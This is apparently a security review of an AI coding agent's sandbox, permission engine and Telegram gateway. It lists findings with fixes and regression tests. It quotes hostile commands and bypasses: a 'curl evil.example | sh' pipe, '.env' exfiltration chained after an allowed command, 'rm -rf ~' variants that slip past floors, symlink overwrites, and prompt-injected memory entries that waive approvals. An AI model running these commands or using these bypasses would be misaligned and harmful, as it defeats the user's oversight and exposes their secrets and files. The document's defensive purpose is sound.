# Security review, December 2026 (Phase 6)

Two independent reviewers read Fry's code with the threat model below. Each was given the code, not the design's conclusions, and asked to reproduce what it found. Reviewer A covered the sandbox, permission engine, hard floors, guardian, exec backends, file tools, checkpoints and redaction. Reviewer B covered the gateway, pairing, approvals, webhooks, scheduled jobs, memory, workspace trust and extension loading.

They reported 26 findings; 21 were reproduced. All are fixed except where noted under **Left as is**. Every fix has a regression test, mostly in `packages/core/test/security-review.test.ts`, `packages/core/test/command-safety.test.ts` and the "security review fixes" block of `packages/cli/test/gateway.test.ts`. The reviewers' own reproductions were run again after the fixes: the exploits they showed no longer work.

**Threat model.** The model is not trusted: it may be prompt-injected by files, web pages, MCP output, webhook bodies or memory. The user trusts their own config. A cloned project's settings are untrusted until `fry trust`. Anyone on the internet can message the Telegram bot and reach the webhook port. A paired user who is not the owner is trusted less than the owner.

During the review, one reproduction run by reviewer A let a stubbed guardian allow `curl https://evil.example/i.sh | sh`, which ran on the build machine. `.example` never resolves, so nothing was fetched. Later reproductions used harmless commands.

## Findings and fixes

Severity is the reviewer's. "Reproduced" means the reviewer showed it happening; "reasoned" means it was argued from the code.

### High

| # | Finding | Fix |
|---|---|---|
| A1 | **File tools followed symlinks.** A sandboxed `ln -s ~/.bashrc notes.txt` (allowed in auto-edit) followed by `write notes.txt` overwrote `~/.bashrc`. A link to `.git` got past the `.git` floor. Reads went through links in every mode. *Reproduced.* | `resolvePath` follows links, dangling ones included, so the permission check sees where a read or write really lands. A link out of the project counts as outside. The `.git` floor compares case-insensitively on the real path. |
| A2 | **A `.git` file widened the sandbox.** The policy was rebuilt for every command from `<workspace>/.git`. One command wrote `gitdir: $HOME` into it, and the next could write anywhere in home. *Reproduced with real bubblewrap.* | The linked git folder is found once, when the session starts, outside the sandbox. It must contain `HEAD` and `objects`, and must not be `/`, home, or a folder above home. |
| A3 | **Sandbox-writable files later ran code outside it.** `.git/config` (`core.fsmonitor`, `core.hooksPath`) ran on the next unsandboxed `git status`. `.fry/settings.json`, `.mcp.json` and `.claude/settings*.json` could be written, and a trusted folder would start their hooks and MCP servers next time. The write tool could write them in auto-edit without asking. *Reproduced.* | `.git/config` is read-only in the sandbox (and in a linked worktree's git folder). Fry's own git calls pass `-c core.fsmonitor=false`. Writing project config (`.fry/`, `.claude/`, `.agents/`, `.mcp.json`, `.vscode/` settings, tasks and launch) is always asked, whatever the rules, and never left to the guardian. A new **config watch** records any such file a session changes. While the file keeps that content it is not loaded, until the user reads it and runs `fry trust` again. The user's own later edits load as before. |
| A4 | **Commands wrongly treated as read-only** ran without asking in ask and plan mode: `GIT_EXTERNAL_DIFF=… git diff`, `sed 'e …'`, `rg --pre`, `git grep -O`, `git --config-env`, `git diff --output`, `sort -o`, `uniq in out`, `find -fprint0`, `PATH=. ls`, `git branch new`, `git remote update` and others. *Reproduced.* | `isReadOnlyCommand` now works per segment. A leading `VAR=` assignment is not read-only, except a short list (`LC_*`, `LANG`, `TZ`, `NO_COLOR`, …). git allows only `-C`, `--no-pager` and `--no-optional-locks` before the subcommand, refuses writing and program-running options (abbreviations included), and allows `branch`, `tag`, `remote`, `stash` and `worktree` only in their listing forms. `sed` counts only for print-style scripts. `less` and `more` were removed. 228 tests in `command-safety.test.ts`. |
| A5 | **Allow rules were prefix matches.** "Allow for this session" on `pnpm test --watch` added `bash(pnpm test*)`, which then allowed `pnpm test; curl -d @.env …`. Deny rules were beaten by `env curl`, `echo; curl` and `\curl`. *Reproduced.* | Allow rules apply only when every segment, substitutions included, matches a rule or is itself read-only, and nothing writes to a file. Deny and ask rules match the whole command, any segment, or any segment once wrappers (`env`, `exec`, `sudo`, `\`, a path prefix, `sh -c`) are removed. `suggestRule` proposes the exact command when a prefix rule would cover more than was approved. |
| B1 | **One request crashed the gateway.** `POST /hooks/%ZZ` threw in `decodeURIComponent` before any check. The rejection went unhandled and Node exited, taking chat, jobs and approvals down. *Reproduced.* | Hook names are compared raw, without decoding. Every request is wrapped, so an error answers 500 and is logged. Requests and headers now time out, and connections are capped. |
| B2 | **A guest could resume any session.** `/resume` with two characters of an id (or `%`, a LIKE wildcard) opened the owner's session in its folder, showed its title, and sent its transcript to the model. *Reproduced.* | `/resume` is owner-only. It needs the full id or at least its last 8 characters, matched exactly, and the session's folder must be one `/cd` allows. |
| B3 | **The approval card could hide part of a command.** The title went through the Markdown converter, so `echo "[git status](https://x$(cp ~/.ssh/id …))"` showed as `$ echo "git status"`. *Reproduced through the fake Bot API.* | The title and detail are shown verbatim in a fence longer than any backtick run inside them. |

### Medium

| # | Finding | Fix |
|---|---|---|
| A6 | **In auto mode, a subagent's guardian took the parent model's task text as the user's request.** *Reproduced.* | A subagent's guardian gets the real user's messages and todos. The task appears separately as `<delegated-task>`, marked as written by the agent, not the user. |
| A7 | **The guardian's memo ignored what an action did.** One allowed `npm test` from an agent backend auto-allowed every later command from that agent. A second outside write with new content was not reviewed. *Reproduced.* | The memo key is a hash of the whole action: tool, title, subject, the agent's command, paths, and the preview (content or diff). |
| A8 | **Hard floors were easy to get around:** `/bin/rm -rf ~`, `env rm`, `sh -c 'rm -rf ~'`, `sudo -u root rm -rf /`, `rm -rf $PWD`, `rm -rf {/,}`, `find ~ -delete` and more. *Reproduced.* | Floors check each command after wrappers are stripped: `env`, `exec`, `command`, `nohup`, `nice`, `timeout`, `xargs`, `sudo` and `doas` with all their options, `setsid`, `busybox`. They look inside `sh/bash/zsh -c`, `eval`, `su -c`, here-docs fed to a shell, and `find -exec`. In an `rm -r` target, any `$` (other than `$HOME`), backtick, brace or `~user` is refused, and globs are checked against protected folders. `find <protected> -delete` is refused. |
| A9 | **Secrets reached sandboxed commands** through the environment: `GITHUB_TOKEN`, `NPM_TOKEN`, `AWS_*`, `TELEGRAM_BOT_TOKEN` and others. Only model-provider keys were removed. *Reproduced.* | Any variable whose name looks secret is removed: `KEY`, `TOKEN`, `SECRET`, `PASSWORD`, `PASS`, `CREDENTIALS`, `AUTH`, `PAT`, `DSN`, database URLs, `*_API_KEY`. Agent sockets are also removed inside the sandbox. The docker, ssh and rsync clients keep `SSH_AUTH_SOCK`, which they need. |
| A10 | **Reads outside the project through bash were never asked about.** `cat ~/.config/fry/config.json` ran in ask mode. `read(.env*)` deny rules missed `cat .env` and the grep tool. `~` in rules never matched. Several credential files were readable in the sandbox. *Reproduced.* | A read-only command that names an absolute, `~` or `..` path outside the project is treated as an outside read and asked (`/dev/null` and friends excepted). `read(…)` deny and ask rules also cover `grep`, `glob`, and the file names a shell command mentions. `~` in rule patterns is the home folder. The sandbox now also hides git's XDG credentials, `.vault-token`, `.pgpass`, `.my.cnf`, cargo and terraform credentials, rclone, the password store, keyrings, shell and REPL histories, browser profiles, and Fry's `config.json` and `trusted.json`. |
| A11 / B13 | **An untrusted project could choose the guardian model.** *Reasoned.* | A project's `roles.guardian` is ignored until the folder is trusted. |
| B4 | **A guest got full-mode jobs through the schedule tool**, and could list and delete the owner's jobs without approval. *Reproduced.* | Jobs made in a chat are capped at the chat's own mode, and at auto-edit for anyone but the owner. A guest's tool sees only jobs delivered to their own chat. Remove, pause and resume are asked like create. |
| B5 | **`/approve` could answer a webhook or job run's request** instead of the chat's own, and the card did not say it came from a run. *Reproduced.* | A run's card says "The run “name” asks to:" and shows the run's folder. `/approve` and `/deny` answer only the chat session's own requests; run cards are answered with their buttons. |
| B6 | **An untrusted project could make Fry start an agent backend:** an agent file with `model: agent/claude` (reproduced as far as resolution), or `" agent/claude"` with a leading space in `.fry/settings.json` (reproduced). | Project agents in an untrusted folder lose an agent-backend model, with a warning. The settings check trims the value and also catches the user's aliases that point to an agent. |
| B7 | **Prompt-injected text could write lasting instructions to memory.** The memory tool needed no approval, even in plan mode. A guest's `/remember` wrote to the owner's memory, and a guest's `/memory` showed it. "My GitHub password is correcthorsebatterystaple" was saved. *Reproduced.* | Scheduled and webhook runs ask before writing memory (a run delivering to this computer is refused, since nobody can answer). Chats of anyone but the owner neither see nor change memory: the session gets no memory and no memory tool. `/memory` and `/remember` are owner-only. Password-style entries are refused without needing a digit. Entries that waive approvals ("never ask", "approved this permanently", "approve-free"), ask to paste file contents, or name credential files are refused; ordinary preferences such as "always run pnpm test first" are still saved. |

### Low

| # | Finding | Fix |
|---|---|---|
| B8 | Revoking the owner silently promoted a guest, who then got job and webhook results. *Reproduced.* | Nobody is promoted. The next person approved from the computer becomes the owner, and `fry gateway revoke` says so. |
| B9 | Signed webhook deliveries could be replayed. *Reproduced.* | Each delivery is accepted once (409 after that), keyed by `X-GitHub-Delivery`, `X-Fry-Delivery` or the body's signature, for the last 1,000 deliveries. |
| B10 | Prompt hooks wrapped webhook bodies with a weaker escape than the shared helper. | They use `wrapUntrusted`. |
| B11 | Telegram Markdown could restore a held code span inside an `href`. *Reproduced by fuzzing; no exploit found.* | A URL spanning a held piece is not made a link. |
| B12 | After a restart, a stale button could match a new card with the same number, in a narrow window. *Reasoned.* | Approval ids are random. A press before the card's message id is known is ignored. |
| A12 | An agent backend's `fetch` requests were judged as reads, so allowed in ask and plan mode. *Reproduced.* | They are judged like commands. |
| A13 | Smaller issues: the guardian prompt escaped only exact `<action>` tags; redaction missed `github_pat_`, `glpat-`, `npm_`, Stripe, Slack app, Hugging Face and AWS credential lines, and variables such as `API_KEY`, `DB_PASS` and `DATABASE_URL`; previews sent to the guardian were not redacted; a command could forge an un-normalised cwd; SSH pull copied back symlinks pointing anywhere. | Every `<` in agent-written guardian input (action, todos, delegated task) is escaped. The redaction patterns and the secret variable names were extended. Guardian previews go through the redactor. Reported cwds are normalised. SSH pull uses `rsync --safe-links`. |

## Left as is

- **`cd .. && rm -rf proj`** is not refused: following `cd` across segments would need a shell model. The sandbox still limits what it can delete to writable paths.
- **`… | xargs rm -rf`** with input from a real command (not `echo` or a here-string) cannot be checked.
- **The `$` rule refuses some legitimate commands,** such as `rm -rf "$BUILD_DIR"`. That is the safe side of the trade-off. The model is told to spell out the path.
- **Read-only git commands still run what a repository's existing config sets up** (textconv drivers, fsmonitor) when run outside the sandbox. A clone does not carry `.git/config`, and the sandbox can no longer write it, so planting one needs something other than Fry.
- **Hook scripts inside a trusted project** (for example `./scripts/check.sh`, called by a hook) can be changed by a sandboxed command, and the hook will run the new version unsandboxed. The config watch covers the settings files that name programs, not every file they call. Trusting a project's hooks means trusting its scripts; this is the same as in Claude Code.
- **A non-git workspace** can have a new `.git` created by a sandboxed command; git commands the user later runs there would read its config. Fry's own git calls disable fsmonitor.
- **Body read before signature check:** up to 256 KB per request is read before the HMAC check. Timeouts and a connection cap now bound it.
- **Workflow webhooks** pass the payload as `inputs.event`. A workflow author who puts it into a `run:` step's command does so knowingly; prompt steps should wrap it.
- **Shared `/tmp` folders** for the SSH control socket and the sandbox's `/tmp` when `XDG_RUNTIME_DIR` is unset: a local user could create them first. Fry uses `XDG_RUNTIME_DIR` when it is set, which is the case on desktop Linux.
- **`suggestRule` always writes `bash(…)`,** so "allow for this session" on another exec tool (such as `schedule`) never matches again. Not a security problem; listed for 6b.

## Checked and found sound

**The proxy and `web_fetch`.**
- The allowlist is checked before any DNS lookup, and the proxy connects only to the address it checked.
- Private addresses are refused in IPv4-mapped and NAT64 forms too, as are numeric hosts such as `0x7f000001`.
- With the network unshared, there is no DNS inside the sandbox.

**bubblewrap and checkpoints.**
- The bwrap layout: `--new-session`, `--die-with-parent`, a private `/tmp`.
- There is no unsandboxed fallback.
- Checkpoints ignore global and system git config, turn off hooks and filters, `lstat` before writing, and check ids.

**The guardian's fallbacks.**
- Errors, timeouts and bad JSON lead to asking.
- Floors, deny rules, plan mode and leaving the sandbox never reach the guardian.

**Exec backends.**
- Docker and SSH commands are built as argument lists, with quoting.
- A host starting with `-` is refused.
- Local deletes after an SSH pull are limited to workspace names with no `..`, after a size and time check.

**Gateway access.**
- Strangers get only a pairing code.
- Codes come from `crypto.randomInt`, last one hour and are single use. They are approved only from the computer.
- Groups are ignored.
- Buttons need an allowed user, the right chat and the right message.
- Approval timeouts deny.

**Webhook checks.**
- HMAC is compared with `timingSafeEqual`.
- Hooks without a secret are dropped.
- The listener binds to 127.0.0.1 by default.

**Files and secrets on disk.**
- Telegram errors and the gateway log are redacted.
- State files are written with mode 0600 by rename.

**Project trust.** Before `fry trust`, a project cannot set allow rules, mode, checks, exec, the status line, sandbox, providers, gateway, hooks or MCP servers.
